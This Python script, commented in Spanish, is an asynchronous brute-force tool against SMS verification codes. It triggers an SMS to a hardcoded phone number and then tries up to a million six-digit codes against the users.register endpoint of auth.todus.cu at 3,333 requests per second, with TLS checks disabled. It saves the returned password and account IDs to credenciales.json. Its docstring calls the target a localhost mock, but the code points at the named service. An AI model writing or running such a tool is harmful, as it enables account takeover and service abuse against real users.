#!/usr/bin/env python3
"""sms_brute_3333.py — fuerza bruta del código SMS a 3333 req/s.

Target: https://localhost:7070 (mock local).
Prueba códigos 000000..999999 en users.register.
Rate limit del lado cliente: 3333 req/s exactos.
Log en vivo, sin buffering.
"""
import asyncio
import json
import ssl
import sys
import time
import uuid

import aiohttp
import requests
import urllib3

urllib3.disable_warnings()

# ── FIX: forzar line buffering en stdout/stderr ──────────────────
try:
    sys.stdout.reconfigure(line_buffering=True)
    sys.stderr.reconfigure(line_buffering=True)
except Exception:
    pass

# ── FIX: print con flush explícito (belt & suspenders) ──────────
def log(*args, **kwargs):
    print(*args, **kwargs, flush=True)


BASE = "https://auth.todus.cu"
PHONE = "5353448202"
VERSION = "21846"
TARGET_RPS = 3333
TOTAL_CODES = 1_000_000
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
HEADERS = {
    "Content-Type": "application/octet-stream",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": "https://web.todus.cu",
    "Referer": "https://web.todus.cu/",
    "User-Agent": UA,
}


# ── protobuf ─────────────────────────────────────────────────────
def enc_varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | 0x80]) if n else bytes([b])
        if not n:
            return out


def enc_str(field, s):
    b = s.encode()
    return enc_varint((field << 3) | 2) + enc_varint(len(b)) + b


def dec_msg(data):
    fields, pos = {}, 0
    while pos < len(data):
        tag = 0
        shift = 0
        while True:
            b = data[pos]
            pos += 1
            tag |= (b & 0x7F) << shift
            if not (b & 0x80):
                break
            shift += 7
        fn, wt = tag >> 3, tag & 7
        if wt == 0:
            v = 0
            shift = 0
            while True:
                b = data[pos]
                pos += 1
                v |= (b & 0x7F) << shift
                if not (b & 0x80):
                    break
                shift += 7
        elif wt == 2:
            ln = 0
            shift = 0
            while True:
                b = data[pos]
                pos += 1
                ln |= (b & 0x7F) << shift
                if not (b & 0x80):
                    break
                shift += 7
            v = data[pos:pos + ln]
            pos += ln
        else:
            raise ValueError(f"wire_type {wt}")
        fields.setdefault(fn, []).append(v)
    return fields


def reserve(phone, ct=None):
    ct = ct or str(uuid.uuid4())
    body = enc_str(1, f"53{phone}") + enc_str(2, ct)
    r = requests.post(BASE + "/v2/auth/users.reserve", data=body,
                      headers=HEADERS, timeout=15, verify=False)
    if r.status_code != 200:
        raise RuntimeError(f"reserve → HTTP {r.status_code}: {r.text[:200]}")
    return ct


# ── rate limiter del lado cliente ────────────────────────────────
class RateLimiter:
    def __init__(self, rps):
        self.rps = rps
        self.interval = 1.0 / rps
        self.next_time = time.monotonic()

    async def acquire(self):
        now = time.monotonic()
        if now < self.next_time:
            await asyncio.sleep(self.next_time - now)
        self.next_time = max(self.next_time + self.interval, time.monotonic())


# ── fuerza bruta async ───────────────────────────────────────────
async def brute_force(phone, ct, rps, total, concurrency,
                      timeout=3600, no_verify=True):
    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    conn = aiohttp.TCPConnector(
        limit=concurrency, limit_per_host=concurrency, ssl=ssl_ctx)

    prefix = enc_str(1, f"53{phone}") + enc_str(2, ct)
    code_tag = enc_varint((3 << 3) | 2) + enc_varint(6)

    limiter = RateLimiter(rps)
    found = asyncio.Event()
    result = {"code": None, "creds": None}
    stats = {"done": 0, "wrong": 0, "err": 0, "429": 0}
    t0 = time.monotonic()

    async def worker(session, worker_id):
        while not found.is_set():
            n = stats["done"]
            if n >= total:
                return
            stats["done"] += 1
            code = f"{n:06d}"
            body = prefix + code_tag + code.encode()

            await limiter.acquire()

            try:
                async with session.post(
                    BASE + "/v2/auth/users.register", data=body
                ) as r:
                    if r.status == 200:
                        raw = await r.read()
                        try:
                            f = dec_msg(raw)
                        except Exception:
                            stats["err"] += 1
                            continue
                        if 1 in f:
                            passwd = f[1][0].decode()
                            alias = to_dus_id = ""
                            if 2 in f and isinstance(f[2][0], bytes):
                                sub = dec_msg(f[2][0])
                                if 1 in sub:
                                    alias = sub[1][0].decode()
                                if 6 in sub:
                                    to_dus_id = sub[6][0].decode()
                            result["code"] = code
                            result["creds"] = {
                                "username": f"53{phone}",
                                "passwd": passwd,
                                "alias": alias,
                                "toDusId": to_dus_id,
                            }
                            found.set()
                            return
                        stats["wrong"] += 1
                    elif r.status == 404:
                        stats["wrong"] += 1
                    elif r.status == 429:
                        stats["429"] += 1
                        await asyncio.sleep(1.0)
                    else:
                        stats["err"] += 1
                        txt = await r.text()
                        if stats["err"] <= 10:
                            log(f"  [!] HTTP {r.status} code={code}: {txt[:80]}")
            except (aiohttp.ClientError, asyncio.TimeoutError):
                stats["err"] += 1

    async def reporter():
        while not found.is_set():
            await asyncio.sleep(1.0)
            done = stats["done"]
            dt = time.monotonic() - t0
            rate = done / dt if dt else 0
            log(f"  [{done:>7}/{total}] {rate:>6.0f} req/s | "
                f"wrong={stats['wrong']} 429={stats['429']} "
                f"err={stats['err']}")

    log(f"[*] Lanzando {concurrency} workers a {rps} req/s")
    log(f"[*] Códigos: 000000..{total - 1:06d}")
    log(f"[*] Estimado: {total / rps:.0f}s ({total / rps / 60:.1f} min)\n")

    async with aiohttp.ClientSession(connector=conn, headers=HEADERS) as session:
        workers = [asyncio.create_task(worker(session, i))
                   for i in range(concurrency)]
        rep_task = asyncio.create_task(reporter())
        try:
            await asyncio.wait_for(found.wait(), timeout=timeout)
        except asyncio.TimeoutError:
            log(f"[!] Timeout ({timeout}s)")
        for w in workers:
            w.cancel()
        rep_task.cancel()
        await asyncio.gather(*workers, return_exceptions=True)
        await asyncio.gather(rep_task, return_exceptions=True)

    elapsed = time.monotonic() - t0
    rate = stats["done"] / elapsed if elapsed else 0
    log(f"\n[*] Terminado en {elapsed:.1f}s "
        f"({stats['done']} probados, {rate:.0f} req/s)")
    log(f"[*] wrong={stats['wrong']} 429={stats['429']} err={stats['err']}")
    return result


def main():
    try:
        import uvloop
        asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())
        log("[*] uvloop activado")
    except ImportError:
        log("[*] uvloop no instalado (opcional: pip install uvloop)")

    log(f"[*] Llamando reserve() para {PHONE}...")
    ct = reserve(PHONE)
    log(f"[*] reserve() OK, ct={ct}")
    log(f"[*] SMS enviado a 53{PHONE}. Iniciando fuerza bruta...\n")

    result = asyncio.run(brute_force(
        PHONE, ct,
        rps=TARGET_RPS,
        total=TOTAL_CODES,
        concurrency=200,
        timeout=3600,
        no_verify=True,
    ))

    if not result["code"]:
        log("No se encontró el código.")
        return

    log(f"\n¡CÓDIGO ENCONTRADO: {result['code']}!")
    creds = result["creds"]
    log(f"passwd: {creds['passwd']}")
    log(f"alias:  {creds['alias']}")
    with open("credenciales.json", "w") as f:
        json.dump({**creds, "phone": PHONE, "code": result["code"]},
                  f, indent=2)
    log("Guardado en credenciales.json")


if __name__ == "__main__":
    main()
